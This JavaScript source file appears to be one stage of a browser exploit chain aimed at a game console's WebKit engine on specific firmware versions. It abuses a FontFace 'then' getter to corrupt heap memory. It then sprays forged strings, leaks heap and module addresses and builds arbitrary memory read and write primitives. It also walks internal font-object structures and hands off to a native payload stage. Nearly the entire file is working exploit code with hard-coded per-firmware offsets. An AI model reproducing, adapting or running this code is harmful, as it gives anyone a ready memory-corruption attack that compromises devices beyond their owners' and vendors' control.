//#region FontRanges native entry
// Reads for locate_stage + the 64 KiB GOT scan + the native pivot/syscall setup
// consume more than the old 160 P45 cycles; 256 leaves headroom without tripling canvas count.
const FR_MAX_CYCLES = 256;
// Per-firmware constants. The 14.00 values were measured on a retail 14.00
// console (2026-12-22) relative to the module base leaked by the corrupted
// object's vtable; that base was cross-confirmed by two independent
// client-vtable matches (the CSSFontFaceSet client vtable ==
// module+wk_fake_client_vtable, and the FontFace wrapper client vtable ==
// module+wk_client_ap), so the RVAs are KASLR-stable.
// FR_V_RVA(14.00) = leaked vtable - module base.
// FR_FUNCTION_AP_RVA(14.00) = observer-wrapper REAL-K-0x0 leak - module base.
// FR_BSS_OFF: the 14.22 value was verified working on 14.00 (ZERO-RUN found,
// full chain completed), so it stays shared.
const FR_FW = (typeof impl !== 'undefined' && 'firmware' in impl) ? String(impl.firmware) : '14.22';
const FR_IS_1400 = FR_FW === '14.00' || FR_FW === '14.10';
const FR_IS_1440 = FR_FW === '14.40' || FR_FW === '14.42';
const FR_V_RVA = FR_IS_1440 ? 0x03198de8 : FR_IS_1400 ? 0x03180c10 : 0x071a08f0;
const FR_BSS_OFF = 0x200100; // verified working on 14.00 as well
const FR_CLIENT_VT_RVA = (typeof impl !== 'undefined' && 'wk_fake_client_vtable' in impl)
  ? impl.wk_fake_client_vtable
  : 0x726d908;
const FR_FUNCTION_AP_RVA = FR_IS_1440 ? 0x031626f0 : FR_IS_1400 ? 0x0314c8f0 : 0x716a6f0;
const FR_ZERO_SCAN_OFF = 0x320;

const fr_ctx = [];
const fr_keep = [];
const fr_spray = [];
const fr_plan = [];
const fr_cache = new Map();

let fr_stage = 0;
let fr_in_getter = false;
let fr_hit_string = -1;
let fr_s_alloc_lo = 0;
let fr_s_alloc_hi = 0;
let fr_leaked_lo = 0;
let fr_leaked_hi = 0;
let fr_vt_lo = 0;
let fr_vt_hi = 0;
let fr_corrupted = null;
let fr_module_lo = 0;
let fr_module_hi = 0;
let fr_B = null;
let fr_M = null;
let fr_face5 = null;
let fr_cf = null;
let fr_obs_client = null;
let fr_obs_table = null;
let fr_obs_impl = null;
let fr_observer = null;
let fr_wrapper = null;
let fr_real_selector = null;
let fr_bucket_list = [];
let fr_client_index = 0;
let fr_walk_mode = 'CHECK';
let fr_current_client = null;
let fr_handoff = null;

function fr_u32(s, o) {
  return (s.charCodeAt(o) | (s.charCodeAt(o + 1) << 8) | (s.charCodeAt(o + 2) << 16) | (s.charCodeAt(o + 3) << 24)) >>> 0;
}

function fr_set32(a, o, v) {
  a[o] = v & 255;
  a[o + 1] = (v >>> 8) & 255;
  a[o + 2] = (v >>> 16) & 255;
  a[o + 3] = (v >>> 24) & 255;
}

function fr_hex8(v) {
  return ('00000000' + (v >>> 0).toString(16)).slice(-8);
}

function fr_ptr_text(lo, hi) {
  return '0x' + fr_hex8(hi) + fr_hex8(lo);
}

function fr_ptr(lo, hi) {
  return hi * 4294967296 + lo;
}

function fr_parts(x) {
  return { lo: x >>> 0, hi: Math.floor(x / 4294967296) >>> 0 };
}

function fr_add_off(lo, hi, off) {
  const n = lo + off;
  const r = { lo: n >>> 0, hi: hi };
  if (n > 0xffffffff) r.hi++;
  if (n < 0) r.hi--;
  r.hi >>>= 0;
  return r;
}

function fr_add_num(address, off) {
  const p = fr_parts(address);
  const r = fr_add_off(p.lo, p.hi, off);
  return fr_ptr(r.lo, r.hi);
}

function fr_compute_to(from) {
  const b = from & ~7;
  let to = b | 4;
  if (to < from) to += 8;
  return to;
}

function fr_pointer_data(lo, hi, off) {
  return [
    { from: lo & 0xffff, to: 0x10ffff, off: off },
    { from: (lo >>> 16) & 0xffff, to: 0x10ffff, off: off + 2 },
    { from: hi & 0x1fffff, to: fr_compute_to(hi & 0x1fffff), off: off + 4 },
  ];
}

function fr_is_heap(lo, hi) {
  return hi === fr_leaked_hi && lo !== 0;
}

function fr_in_module(lo, hi) {
  return hi === fr_module_hi && lo > fr_module_lo && ((lo - fr_module_lo) >>> 0) < 0x8000000;
}

function fr_log(tag, data) {
  beacon(tag, String(data));
  flush_beacons();
}

function fr_abort(reason) {
  try {
    delete FontFace.prototype.then;
  } catch (ignore) {}
  fr_log('ABORT', reason);
  verdict(reason, 'fail');
}

function fr_inner_sizes(family, arr, tag, chr) {
  for (let i = 0; i < 5; i++) {
    const c = document.createElement('canvas');
    c.width = c.height = 10;
    arr.push(c);
    const ic = c.getContext('2d');
    ic.font = (11 + i) + 'px ' + family;
    ic.measureText(chr);
    if (i < 4) fr_log(tag + '-SZ', 'i=' + (i + 1));
  }
}

function fr_make_forge_spray(target_lo, target_hi, count, arr) {
  const codes = [];
  for (let z = 0; z < 824; z++) codes[z] = 0;
  for (let b = 0; b < 8; b++) {
    const off = 68 + 104 * b;
    fr_set32(codes, off, target_lo);
    fr_set32(codes, off + 4, target_hi);
    fr_set32(codes, off + 8, 1);
    fr_set32(codes, off + 12, 0);
  }
  for (let j = 0; j < count; j++) arr.push(String.fromCharCode.apply(null, codes));
}

function fr_sync_cycle(d) {
  if (fr_stage + 1 > FR_MAX_CYCLES) throw new Error('FR_CYCLE_LIMIT');
  fr_stage++;
  __perf_counters.frStageLast = fr_stage;
  if (fr_stage > __perf_counters.frStageMax) __perf_counters.frStageMax = fr_stage;
  const s = fr_stage;
  fr_plan[s] = d;
  const ur = 'U+' + d.from.toString(16).toUpperCase() + '-' + d.to.toString(16).toUpperCase();
  const face = new FontFace('FR' + s, 'local(serif)', { unicodeRange: ur });
  if (s === 5) fr_face5 = face;
  face.loaded;
  document.fonts.add(face);
  try {
    fr_ctx[s - 1].font = '10px FR' + s;
    fr_ctx[s - 1].measureText(String.fromCharCode(d.from));
  } catch (e) {
    fr_log('S' + s + '-X', e.name);
  }
  return s;
}

function fr_sync_redirect_parts(lo, hi, label) {
  const ds = fr_pointer_data(lo, hi, 8);
  for (let i = 0; i < 3; i++) {
    const a = fr_add_off(fr_s_alloc_lo, fr_s_alloc_hi, ds[i].off);
    fr_sync_cycle({ from: ds[i].from, to: ds[i].to, targetLo: a.lo, targetHi: a.hi, label: label + '-R' + i });
  }
}

function fr_sync_redirect(address, label) {
  const p = fr_parts(address);
  fr_sync_redirect_parts(p.lo, p.hi, label);
}

// P45 directed write of an 8-byte pointer at addr (three overlapping 2-byte pieces; the last
// write's `to` collateral lands at addr+8..addr+11).
function fr_sync_write_pointer(addrLo, addrHi, valueLo, valueHi, label) {
  const ds = fr_pointer_data(valueLo, valueHi, 0);
  for (let i = 0; i < 3; i++) {
    const a = fr_add_off(addrLo, addrHi, ds[i].off);
    fr_sync_cycle({ from: ds[i].from, to: ds[i].to, targetLo: a.lo, targetHi: a.hi, label: label + '-P' + i });
  }
}

// P45 directed write of one 8-byte pair: from (4 bytes) at addr, to (4 bytes) at addr+4.
function fr_sync_write_pair(addrLo, addrHi, from, to, label) {
  fr_sync_cycle({ from, to, targetLo: addrLo, targetHi: addrHi, label });
}

// Yield delay after an async redirect. The earlier 10 ms default (v1.0.6) is
// restored for every firmware: the faster 3 ms tuning caused intermittent
// failures, so fast values are opt-in through the URL only.
//   ?fryield=<ms>  (default 10)
const FR_YIELD_MS = (function () {
  try {
    const m = /[?&]fryield=(\d+)/.exec(window.location.search || '');
    if (!m) return 10;
    const v = Number(m[1]);
    return Number.isFinite(v) ? Math.max(0, Math.min(500, v)) : 10;
  } catch (e) {
    return 10;
  }
})();

// Stage delay: 10 ms (v1.0.6-safe) is the default; lower it only via the URL.
//   ?frdelay=<ms> / ?frstagedelay=<ms>  (default 10)
const FR_STAGE_DELAY_MS = (function () {
  try {
    const m = /[?&]fr(?:stage)?delay=(\d+)/.exec(window.location.search || '');
    if (!m) return 10;
    const v = Number(m[1]);
    return Number.isFinite(v) ? Math.max(0, Math.min(500, v)) : 10;
  } catch (e) {
    return 10;
  }
})();

function fr_yield(ms) {
  return new Promise((resolve) => setTimeout(resolve, ms));
}

async function fr_async_redirect(address, label) {
  fr_sync_redirect(address, label);
  await fr_yield(FR_YIELD_MS);
}

function fr_read_memory(address, length, label) {
  const addr = to_number(address);
  const size = to_number(length);
  if (addr <= 0) throw new RangeError('invalid read address');
  if (size <= 0 || size > 0x10000) throw new RangeError('invalid read length: ' + length);

  const out = [];
  let done = 0;
  while (done < size) {
    const current = addr + done;
    const page = Math.floor(current / 4096) * 4096;
    const offset = current - page;
    const take = Math.min(size - done, 4096 - offset);
    let bytes = fr_cache.get(page);
    if (!bytes) {
      fr_sync_redirect(page, 'READ_' + label);
      bytes = new Array(4096);
      for (let i = 0; i < 4096; i++) bytes[i] = fr_corrupted.charCodeAt(i) & 255;
      if (fr_cache.size >= 24) fr_cache.clear();
      fr_cache.set(page, bytes);
    }
    for (let i = 0; i < take; i++) out.push(bytes[offset + i]);
    done += take;
  }
  if (label && (label.includes('CLIENT_SET') || label === 'CLIENT_TABLE_HEADER' || label === 'CLIENT_TABLE_BUCKETS' || label === 'STAGE_SOURCES_VECTOR' || label === 'FAKE_CLIENT_VTABLE' || label === 'ERRNO_GOT' || label === 'STRERROR_GOT')) {
    fr_read_log.push(label + '|0x' + hex64(addr) + '|' + size + '|' + hex_bytes(out));
  }
  return out;
}

const fr_read_log = [];
setInterval(() => {
  if (!fr_read_log.length) return;
  const chunk = fr_read_log.splice(0, 40);
  beacon('FR-READ', chunk.join(' ; '));
  flush_beacons();
}, 1500);

// Read a large contiguous region with ONE m_data8 redirect (the corrupted string's m_length is
// ~0x10FFFF, so up to ~1 MiB can be read without per-page redirects). Range must be mapped.
function fr_read_contiguous(address, length) {
  const addr = to_number(address);
  if (addr <= 0) throw new RangeError('invalid read address');
  if (length <= 0 || length > 0x110000) throw new RangeError('invalid contiguous read length');
  fr_sync_redirect(addr, 'CONTIG');
  const n = Math.min(length, fr_corrupted.length);
  const out = new Array(length);
  for (let i = 0; i < n; i++) out[i] = fr_corrupted.charCodeAt(i) & 255;
  for (let i = n; i < length; i++) out[i] = 0;
  out.readable = n;
  return out;
}

function fr_read_direct_qword(address, label) {
  fr_sync_redirect(address, label || 'DIRECT');
  return fr_ptr(fr_u32(fr_corrupted, 0), fr_u32(fr_corrupted, 4));
}

function fr_refresh_consumer_table() {
  if (!fr_cf) return;
  const table = fr_read_direct_qword(fr_cf + 0x58, 'CONSUMER_TABLE');
  put64(winner_view, TABLE_OFFSET, table);
  put32(winner_view, OP_COUNT_OFFSET, 1);
  fr_log('CONSUMER-TABLE-CURRENT', '0x' + hex64(table));
  put32(winner_view, MAX_OP_OFFSET, 512);
}

function fr_configure_map_face(dp) {
  put32(winner_view, FACE_REF_OFFSET, 0x100);
  put64(winner_view, PROPERTY_POINTER_OFFSET, dp);
  put64(winner_view, PROPERTY_TAG_OFFSET, 0);
  put64(winner_view, FAMILY_OFFSET, 0);
  clear_ranges();
  clear_sources();
  fr_refresh_consumer_table();
  winner_view[LOAD_BEHAVIOR_OFFSET] = 0;
  winner_view[STATUS_OFFSET] = 0;
  winner_view[OVERRIDE_OFFSET] = 0;
}

async function fr_walk_step(idx) {
  const S = fr_corrupted;
  if (fr_walk_mode === 'CHECK') {
    const vpl = fr_u32(S, 0);
    const vph = fr_u32(S, 4);
    const vt_ok = fr_in_module(vpl, vph) && ((vpl - fr_module_lo) >>> 0) === FR_CLIENT_VT_RVA;
    const otl = fr_u32(S, 0x58);
    const oth = fr_u32(S, 0x5c);
    fr_log('CLIENT-VT-' + fr_client_index, fr_ptr_text(vpl, vph) + (vt_ok ? '=CSSFontFaceSet=OK' : '=BAD'));
    fr_log('CLIENT-OBSERVER-TABLE-' + fr_client_index, fr_ptr_text(otl, oth));
    // Only the CSSFontFaceSet client (vtable FR_CLIENT_VT_RVA) owns m_fontModifiedObservers at +0x58.
    // The other CSSFontFace::Client subclasses (CSSFontSelector, FontFace) may carry unrelated
    // non-zero data at +0x58, so treat +0x58 as an observer table only when the vtable matches.
    if (vt_ok && otl !== 0 && fr_is_heap(otl, oth)) {
      fr_obs_client = fr_current_client;
      fr_obs_table = { lo: otl, hi: oth };
      mark_time('fontranges: observer table found');
      fr_walk_mode = 'OBSERVER-IMPL';
      await fr_async_redirect(fr_ptr(otl, oth), 'OBSERVER-TABLE');
      return true;
    }
    fr_client_index++;
    // Scan ALL harvested buckets (fr_bucket_list holds up to 8). The old cap of 4
    // aborted with no-observer-client whenever the CSSFontFaceSet landed in bucket
    // 5-8 by heap luck, even though it was already in the list.
    if (fr_client_index >= fr_bucket_list.length) {
      fr_abort('no-observer-client');
      return false;
    }
    fr_walk_mode = 'READ-CLIENT';
    const b = fr_bucket_list[fr_client_index];
    await fr_async_redirect(fr_ptr(b.lo, b.hi), 'BUCKET-' + fr_client_index);
    return true;
  }
  if (fr_walk_mode === 'READ-CLIENT') {
    const clo = fr_u32(S, 8);
    const chi = fr_u32(S, 12);
    fr_log('CLIENT-' + fr_client_index, fr_ptr_text(clo, chi));
    if (!fr_is_heap(clo, chi)) {
      // Empty bucket slot: advance to the next bucket instead of aborting.
      if (fr_client_index + 1 >= fr_bucket_list.length) {
        fr_abort('no-client');
        return false;
      }
      fr_client_index++;
      fr_walk_mode = 'READ-CLIENT';
      const b = fr_bucket_list[fr_client_index];
      await fr_async_redirect(fr_ptr(b.lo, b.hi), 'BUCKET-' + fr_client_index);
      return true;
    }
    fr_current_client = { lo: clo, hi: chi };
    fr_walk_mode = 'CHECK';
    await fr_async_redirect(fr_ptr(clo, chi), 'CLIENT-' + fr_client_index);
    return true;
  }
  if (fr_walk_mode === 'OBSERVER-IMPL') {
    let il = 0;
    let ih = 0;
    for (let ob = 0; ob < 8; ob++) {
      const plo = fr_u32(S, ob * 8);
      const phi = fr_u32(S, ob * 8 + 4);
      if (fr_is_heap(plo, phi)) {
        il = plo;
        ih = phi;
        break;
      }
    }
    fr_log('OBSERVER-WEAKPTR', fr_ptr_text(il, ih));
    if (!il) {
      fr_abort('no-observer-weakptr');
      return false;
    }
    fr_obs_impl = { lo: il, hi: ih };
    fr_walk_mode = 'OBSERVER';
    await fr_async_redirect(fr_ptr(il, ih), 'OBSERVER-IMPL');
    return true;
  }
  if (fr_walk_mode === 'OBSERVER') {
    const ol = fr_u32(S, 8);
    const oh = fr_u32(S, 12);
    fr_log('OBSERVER', fr_ptr_text(ol, oh));
    if (!fr_is_heap(ol, oh) || (fr_obs_impl && ol === fr_obs_impl.lo)) {
      fr_abort('invalid-observer');
      return false;
    }
    fr_observer = { lo: ol, hi: oh };
    mark_time('fontranges: observer found');
    fr_walk_mode = 'WRAPPER';
    await fr_async_redirect(fr_ptr(ol, oh), 'OBSERVER');
    return true;
  }
  if (fr_walk_mode === 'WRAPPER') {
    const wl = fr_u32(S, 8);
    const wh = fr_u32(S, 12);
    fr_log('ORIG-WRAPPER', fr_ptr_text(wl, wh));
    const bl = fr_u32(S, 0);
    const bh = fr_u32(S, 4);
    const back_ok = fr_obs_impl && bl === fr_obs_impl.lo && (bh & 0xffff) === (fr_obs_impl.hi & 0xffff);
    fr_log('OBSERVER-IMPL-BACKPTR', fr_ptr_text(bl, bh) + (back_ok ? '=OK' : '=BAD'));
    if (!fr_is_heap(wl, wh) || (fr_observer && wl === fr_observer.lo) || !back_ok) {
      fr_abort('invalid-callable-wrapper');
      return false;
    }
    fr_wrapper = { lo: wl, hi: wh };
    mark_time('fontranges: wrapper found');
    fr_walk_mode = 'FUNCTION';
    await fr_async_redirect(fr_ptr(wl, wh), 'ORIG-WRAPPER');
    return true;
  }
  if (fr_walk_mode === 'FUNCTION') {
    for (let q = 0; q < 4; q++) fr_log('REAL-K-0x' + (q * 8).toString(16), fr_ptr_text(fr_u32(S, q * 8), fr_u32(S, q * 8 + 4)));
    fr_real_selector = { lo: fr_u32(S, 8), hi: fr_u32(S, 12) };
    const ap = fr_add_off(fr_module_lo, fr_module_hi, FR_FUNCTION_AP_RVA);
    const vt = { lo: fr_u32(S, 0), hi: fr_u32(S, 4) };
    if (vt.lo !== ap.lo || vt.hi !== ap.hi) {
      fr_abort('function-vtable-mismatch');
      return false;
    }
    fr_walk_mode = 'ZERO';
    await fr_async_redirect(fr_B + FR_ZERO_SCAN_OFF, 'ZERO-SCAN');
    return true;
  }
  if (fr_walk_mode === 'ZERO') {
    let run = -1;
    let zrun = 0;
    for (let q = 0; q < 512; q++) {
      const zl = fr_u32(S, q * 8);
      const zh = fr_u32(S, q * 8 + 4);
      if (zl === 0 && zh === 0) {
        zrun++;
        if (zrun >= 64) {
          run = q - 63;
          break;
        }
      } else zrun = 0;
    }
    if (run < 0) {
      fr_abort('no-zero-run');
      return false;
    }
    fr_M = fr_B + FR_ZERO_SCAN_OFF + run * 8;
    fr_log('ZERO-RUN', 'off=0x' + (run * 8).toString(16) + ';M=0x' + hex64(fr_M));
    mark_time('fontranges: zero run found');
    fr_walk_mode = 'DONE';
    return true;
  }
  if (fr_walk_mode === 'DONE') {
    fr_finish_init();
    return false;
  }
  return false;
}

async function fr_init_walk() {
  try {
    mark_time('fontranges: client walk start');
    for (let i = 0; i < 3; i++) fr_sync_cycle(fr_plan[3 + i]);
    await fr_async_redirect(fr_ptr(fr_leaked_lo, fr_leaked_hi), 'FA');

    const al = fr_u32(fr_corrupted, 12);
    const ah = fr_u32(fr_corrupted, 16);
    fr_log('ACTIVE-FA5', fr_ptr_text(al, ah));
    if (!fr_is_heap(al, ah) || al === fr_leaked_lo) {
      fr_abort('invalid-active-fa5');
      return;
    }
    await fr_async_redirect(fr_ptr(al, ah), 'ACTIVE');

    const cl = fr_u32(fr_corrupted, 32);
    const ch = fr_u32(fr_corrupted, 36);
    fr_log('CF', fr_ptr_text(cl, ch));
    if (!fr_is_heap(cl, ch)) {
      fr_abort('invalid-cf');
      return;
    }
    fr_cf = fr_ptr(cl, ch);
    await fr_async_redirect(fr_cf, 'CF');

    const tl = fr_u32(fr_corrupted, 0x58);
    const th = fr_u32(fr_corrupted, 0x5c);
    fr_log('CLIENT-TABLE', fr_ptr_text(tl, th));
    if (!fr_is_heap(tl, th)) {
      fr_abort('invalid-client-table');
      return;
    }
    await fr_async_redirect(fr_ptr(tl, th), 'CLIENT-TABLE');

    fr_bucket_list = [];
    for (let bi = 0; bi < 8; bi++) {
      const clo = fr_u32(fr_corrupted, bi * 8);
      const chi = fr_u32(fr_corrupted, bi * 8 + 4);
      if (fr_is_heap(clo, chi)) fr_bucket_list.push({ lo: clo, hi: chi });
    }
    fr_log('BUCKET-COUNT', fr_bucket_list.length);
    mark_time('fontranges: buckets collected');
    if (!fr_bucket_list.length) {
      fr_abort('no-client-bucket');
      return;
    }
    fr_current_client = null;
    fr_client_index = 0;
    fr_walk_mode = 'READ-CLIENT';
    await fr_async_redirect(fr_ptr(fr_bucket_list[0].lo, fr_bucket_list[0].hi), 'BUCKET-0');

    while (fr_walk_mode !== 'DONE') {
      if (!(await fr_walk_step(0))) return;
    }
    fr_finish_init();
  } catch (e) {
    fr_abort('INIT_WALK_' + String((e && e.message) || e).slice(0, 120));
  }
}


function fr_find_wrapper() {
  const wrapper_impl = fr_read_direct_qword(fr_cf + 0x68, 'WRAPPER_IMPL');
  fr_log('WRAPPER-IMPL', '0x' + hex64(wrapper_impl));
  if (!is_heap_pointer(wrapper_impl)) return null;
  const weak_face = fr_read_direct_qword(wrapper_impl + 8, 'WEAK_FACE');
  fr_log('WEAK-FACE', '0x' + hex64(weak_face));
  if (!is_heap_pointer(weak_face)) return null;
  const client_ap = fr_read_direct_qword(weak_face, 'WRAPPER_VTABLE');
  const expected_ap = fr_add_off(fr_module_lo, fr_module_hi, impl.wk_client_ap);
  const expected_client_ap = fr_ptr(expected_ap.lo, expected_ap.hi);
  fr_log('WRAPPER-VT', 'actual=0x' + hex64(client_ap) + '|expected=0x' + hex64(expected_client_ap) + '|baseLo=0x' + fr_hex8(fr_module_lo) + '|baseHi=0x' + fr_hex8(fr_module_hi) + '|rva=0x' + hex64(impl.wk_client_ap));
  if (client_ap !== expected_client_ap) return null;
  const backing = fr_read_direct_qword(weak_face + 0x10, 'WRAPPER_BACKING');
  const promise = fr_read_direct_qword(weak_face + 0x18, 'WRAPPER_PROMISE');
  fr_log('WRAPPER-FIELDS', 'backing=0x' + hex64(backing) + '|cf=0x' + hex64(fr_cf) + '|promise=0x' + hex64(promise));
  if (backing !== fr_cf) {
    fr_log('WRAPPER-BAD-BACKING', 'backing=0x' + hex64(backing) + '|cf=0x' + hex64(fr_cf));
    return null;
  }
  return { weak_face: weak_face, backing: backing, loaded_promise: promise };
}

function fr_finish_init() {
  try {
    mark_time('fontranges: client walk done');
    fr_log('HANDOFF_BEGIN', 'cf=0x' + hex64(fr_cf));
    const found = fr_find_wrapper();
    if (!found) {
      fr_abort('HANDOFF_WRAPPER_MISS');
      return;
    }
    mark_time('fontranges: wrapper impl validated');
    target = fr_face5;
    if (!target) {
      fr_abort('HANDOFF_TARGET_MISS');
      return;
    }
    const family_name = 'fr_' + hex32((Date.now() >>> 0) & 0xffffffff);
    const packed_properties = fr_cf + 0xa0;
    fr_handoff = {
      backing: found.backing,
      weak_face: found.weak_face,
      loaded_promise: found.loaded_promise,
      packed_properties: packed_properties,
      family_name: family_name,
      properties_context: fr_ctx[0],
    };
    winner_view = new Uint8Array(192);
    put64(winner_view, PROPERTY_POINTER_OFFSET, packed_properties);
    put64(winner_view, WRAPPER_OFFSET, fr_ptr(fr_wrapper.lo, fr_wrapper.hi));
    fr_refresh_consumer_table();

    const stage_set = font_sets[1];
    const original_add = stage_set.add.bind(stage_set);
    stage_set.add = function (face) {
      const result = original_add(face);
      fr_refresh_consumer_table();
      return result;
    };

    configure_map_face = fr_configure_map_face;
    fr_log('HANDOFF_READY', 'wrapper=0x' + hex64(found.weak_face) + '|backing=0x' + hex64(found.backing) + '|cf=0x' + hex64(fr_cf));
    mark_time('fontranges: handoff -> native');
    boot_native_stage(fr_handoff).catch((error) => verdict('STAGE_BOOT|' + String((error && error.message) || error).slice(0, 120), 'fail'));
  } catch (e) {
    fr_abort('HANDOFF_' + String((e && e.message) || e).slice(0, 120));
  }
}

function fr_init_stage_two() {
  mark_time('fontranges: stage 2');
  fr_stage = 2;
  const face2 = new FontFace('FR2', 'local(serif)', { unicodeRange: 'U+2-10FFFF' });
  face2.loaded;
  document.fonts.add(face2);
  try {
    fr_ctx[1].font = '10px FR2';
    fr_ctx[1].measureText('a');
    fr_log('S2-OK', 'ok');
  } catch (e) {
    fr_log('S2-X', e.name);
  }
  setTimeout(function () {
    /* Delay was a fixed 100 ms; tune from URL: ?frdelay=<ms> (default 20). */
    fr_corrupted = fr_spray[0][fr_hit_string];
    if (fr_corrupted.length <= 824) {
      fr_abort('no-OOB');
      return;
    }
    fr_vt_lo = fr_u32(fr_corrupted, 0);
    fr_vt_hi = fr_u32(fr_corrupted, 4);
    fr_log('VT', fr_ptr_text(fr_vt_lo, fr_vt_hi));
    const base = fr_add_off(fr_vt_lo, fr_vt_hi, -FR_V_RVA);
    fr_module_lo = base.lo;
    fr_module_hi = base.hi;
    fr_B = fr_ptr(fr_vt_lo, fr_vt_hi) + FR_BSS_OFF;
    const ds = fr_pointer_data(0xdead1337, 0, 0);
    for (let i = 0; i < 3; i++) {
      const a = fr_add_off(fr_leaked_lo, fr_leaked_hi, ds[i].off);
      fr_plan[3 + i] = { from: ds[i].from, to: ds[i].to, targetLo: a.lo, targetHi: a.hi, label: 'FA-VT-P' + i };
    }
    fr_init_walk();
  }, FR_STAGE_DELAY_MS);
}

function fr_init_stage_one() {
  mark_time('fontranges: stage 1');
  const face1 = new FontFace('FR1', 'local(serif)');
  fr_stage = 1;
  face1.loaded;
  document.fonts.add(face1);
  try {
    fr_ctx[0].font = '10px FR1';
    fr_ctx[0].measureText('a');
    fr_log('S1-OK', 'ok');
  } catch (e) {
    fr_log('S1-X', e.name);
  }
  setTimeout(function () {
    let cand = 0;
    for (let i = 0; i < fr_spray[0].length; i++) {
      for (let b = 0; b < 8; b++) {
        const off = 68 + 104 * b;
        const lo = fr_u32(fr_spray[0][i], off);
        const hi = fr_u32(fr_spray[0][i], off + 4);
        const cap = fr_u32(fr_spray[0][i], off + 8);
        const sz = fr_u32(fr_spray[0][i], off + 12);
        if ((lo || hi) && sz > 0 && cap === 1) {
          cand++;
          if (cand === 1) {
            fr_leaked_lo = lo;
            fr_leaked_hi = hi;
            fr_hit_string = i;
            const ioff = 104 * (b + 1);
            fr_s_alloc_lo = (lo - ioff) >>> 0;
            fr_s_alloc_hi = hi;
            if (lo < ioff) fr_s_alloc_hi--;
          }
        }
      }
    }
    if (!cand) {
      fr_abort('no-leak');
      return;
    }
    fr_log('FA', fr_ptr_text(fr_leaked_lo, fr_leaked_hi));
    mark_time('fontranges: stage1 leak found');
    fr_init_stage_two();
  }, FR_STAGE_DELAY_MS);
}

function fr_prepare() {
  for (let i = 0; i < FR_MAX_CYCLES; i++) {
    const c = document.createElement('canvas');
    c.width = c.height = 10;
    c.id = 'frc' + (i + 1);
    c.style.display = 'none';
    document.body.appendChild(c);
    fr_ctx.push(c.getContext('2d'));
    fr_keep.push([]);
    fr_spray.push([]);
  }
  while (font_sets.length < 3) font_sets.push(new FontFaceSet([]));

  Object.defineProperty(FontFace.prototype, 'then', {
    configurable: true,
    get: function () {
      if (fr_in_getter) return undefined;
      fr_in_getter = true;
      const s = fr_stage;
      fr_log('S' + s + '-G', 'f');
      try {
        if (s === 1) {
          fr_inner_sizes('FR1', fr_keep[0], 'S1', 'a');
          for (let i = 0; i < 400; i++) fr_spray[0].push(String.fromCharCode(0).repeat(824));
        } else if (s === 2) {
          fr_inner_sizes('FR2', fr_keep[1], 'S2', 'a');
          fr_make_forge_spray(fr_s_alloc_lo, fr_s_alloc_hi, 400, fr_spray[1]);
        } else {
          const d = fr_plan[s];
          if (!d) throw new Error('UNINITIALIZED-CYCLE-' + s);
          fr_inner_sizes('FR' + s, fr_keep[s - 1], 'S' + s, String.fromCharCode(d.from));
          fr_make_forge_spray(d.targetLo, d.targetHi, 500, fr_spray[s - 1]);
          fr_log('S' + s + '-OP', d.label);
        }
      } catch (e) {
        fr_log('S' + s + '-ERR', e.name + ':' + e.message);
      }
      fr_in_getter = false;
      return undefined;
    },
  });
}

async function fontranges_main() {
  if (!check_environment()) return userland_done;
  mark_time('fontranges: start');
  logger.info('fontRanges native entry: read-only bootstrap');
  try { new Worker('/hb.js'); } catch (ignore_hb) {}
  fr_prepare();
  mark_time('fontranges: prepared (256 canvases)');
  read_memory = fr_read_memory;
  fail_after(120000);
  fr_init_stage_one();
  return userland_done;
}
//#endregion
